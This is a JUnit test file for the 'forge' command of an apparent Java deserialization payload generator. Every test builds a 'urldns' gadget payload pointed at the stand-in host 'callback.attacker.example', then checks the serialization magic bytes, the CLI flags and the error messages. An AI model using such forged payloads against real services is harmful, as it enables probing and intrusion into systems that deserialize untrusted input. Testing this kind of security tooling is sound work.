package labs.fecai.deserf.cli;

import labs.fecai.deserf.core.ProbeCountingFactory;
import org.junit.jupiter.api.BeforeAll;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

import java.nio.file.Files;
import java.nio.file.Path;
import java.util.Arrays;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertTrue;

class DeserfForgeTest {

    private static final String SPEC = "http://callback.attacker.example/probe";

    @TempDir
    Path tempDir;

    @BeforeAll
    static void installSilentFactory() {
        ProbeCountingFactory.installOnce();
    }

    @Test
    void forgeWritesPayloadStartingWithMagic() throws Exception {
        Path payload = forgeTo("payload.bin");
        byte[] bytes = Files.readAllBytes(payload);
        assertEquals((byte) 0xac, bytes[0]);
        assertEquals((byte) 0xed, bytes[1]);
        assertEquals(0x00, bytes[2]);
        assertEquals(0x05, bytes[3]);
    }

    @Test
    void forgePrintsStatusLineToStdout() {
        Path payload = tempDir.resolve("status.bin");
        CliRunner.CliResult result = CliRunner.run(
                "forge", "--gadget", "urldns", "--url", SPEC, "-o", payload.toString());
        assertEquals(0, result.exit(), result.stderr());
        assertTrue(result.stdout().contains("wrote " + payload));
    }

    @Test
    void forgeHexPrintsHexDump() {
        CliRunner.CliResult result = CliRunner.run("forge", "--gadget", "urldns", "--url", SPEC, "--hex");
        assertEquals(0, result.exit());
        assertTrue(result.stdout().startsWith("00000000"));
        assertTrue(result.stdout().contains("ac ed 00 05"));
        assertFalse(result.stdout().contains("wrote"));
    }

    @Test
    void forgeQuietSuppressesStatusButKeepsHex() {
        Path payload = tempDir.resolve("quiet.bin");
        CliRunner.CliResult result = CliRunner.run(
                "forge", "--gadget", "urldns", "--url", SPEC, "-o", payload.toString(), "--hex", "-q");
        assertEquals(0, result.exit());
        assertTrue(result.stdout().contains("ac ed 00 05"));
        assertFalse(result.stdout().contains("wrote"));
    }

    @Test
    void forgeRequiresOutputTarget() {
        CliRunner.CliResult result = CliRunner.run("forge", "--gadget", "urldns", "--url", SPEC);
        assertEquals(2, result.exit());
        assertTrue(result.stderr().contains("-o FILE or --hex"));
    }

    @Test
    void forgeRequiresGadgetFlag() {
        CliRunner.CliResult result = CliRunner.run(
                "forge", "--url", SPEC, "-o", tempDir.resolve("x.bin").toString());
        assertEquals(2, result.exit());
        assertTrue(result.stderr().contains("requires --gadget"));
    }

    @Test
    void forgeRequiresUrlFlag() {
        CliRunner.CliResult result = CliRunner.run(
                "forge", "--gadget", "urldns", "-o", tempDir.resolve("x.bin").toString());
        assertEquals(2, result.exit());
        assertTrue(result.stderr().contains("requires --url"));
    }

    @Test
    void unknownGadgetIsUsageError() {
        CliRunner.CliResult result = CliRunner.run(
                "forge", "--gadget", "nope", "--url", SPEC, "-o", tempDir.resolve("x.bin").toString());
        assertEquals(2, result.exit());
        assertTrue(result.stderr().contains("unknown gadget: nope"));
    }

    @Test
    void forgeRejectsHostlessUrl() {
        CliRunner.CliResult result = CliRunner.run(
                "forge", "--gadget", "urldns", "--url", "http:///nohost", "--hex");
        assertEquals(2, result.exit());
        assertTrue(result.stderr().contains("no host"));
    }

    @Test
    void forgeRejectsNonHttpScheme() {
        CliRunner.CliResult result = CliRunner.run(
                "forge", "--gadget", "urldns", "--url", "ftp://host.example/file", "--hex");
        assertEquals(2, result.exit());
        assertTrue(result.stderr().contains("http or https"));
    }

    @Test
    void forgeRejectsDuplicateFlag() {
        CliRunner.CliResult result = CliRunner.run(
                "forge", "--gadget", "urldns", "--url", SPEC,
                "-o", tempDir.resolve("a.bin").toString(), "-o", tempDir.resolve("b.bin").toString());
        assertEquals(2, result.exit());
        assertTrue(result.stderr().contains("duplicate flag"));
    }

    @Test
    void forgeRejectsValueMissingForFlag() {
        CliRunner.CliResult result = CliRunner.run("forge", "--gadget", "urldns", "--url");
        assertEquals(2, result.exit());
        assertTrue(result.stderr().contains("missing value for flag: --url"));
    }

    @Test
    void forgeIsDeterministicAcrossRuns() throws Exception {
        Path first = forgeTo("first.bin");
        Path second = forgeTo("second.bin");
        assertTrue(Arrays.equals(Files.readAllBytes(first), Files.readAllBytes(second)));
    }

    private Path forgeTo(String name) {
        Path payload = tempDir.resolve(name);
        CliRunner.CliResult result = CliRunner.run(
                "forge", "--gadget", "urldns", "--url", SPEC, "-o", payload.toString());
        assertEquals(0, result.exit(), result.stderr());
        return payload;
    }
}
